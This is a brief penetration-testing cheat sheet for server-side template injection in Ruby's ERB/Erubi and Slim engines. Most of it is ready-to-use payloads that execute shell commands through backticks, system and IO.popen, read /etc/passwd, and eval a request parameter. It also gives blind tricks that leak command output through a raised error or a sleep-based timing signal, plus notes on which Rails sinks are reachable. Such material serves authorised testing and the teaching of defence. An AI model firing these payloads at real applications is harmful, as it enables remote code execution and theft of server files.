# SSTI — Ruby engines (ERB/Erubi, Slim)

## ERB / Erubi

**Mechanism** — ERB `<%= %>` / `<% %>` execute Ruby directly, no sandbox. RCE is immediate; the only
choice is whether you need the output inline.
```
<%= 7*7 %>                     # 49 → evaluation
<%= `id` %>                    # backticks — command output inline
<%= system('id') %>            # runs; returns true/false (no output inline)
<%= IO.popen('id').read %>
<%= File.read('/etc/passwd') %>
<%= eval(params[:x]) %>        # if a param already reaches eval, chain from there
```
Rails note: SSTI needs user input reaching `ERB.new(user).result` or `render inline: user`. A
user-controlled *template name* passed to `render` is instead a partial-traversal LFI/RCE — a different
bug. Slim/Haml embedded in Rails views can also reach Ruby via interpolation.

## Slim

```
#{ `id` }
#{ system('id') }
```

**Blind oracle** — `<%= raise(`id`) %>` surfaces command output in the 500 body; `<%= sleep(5) %>`
gives a timing signal.
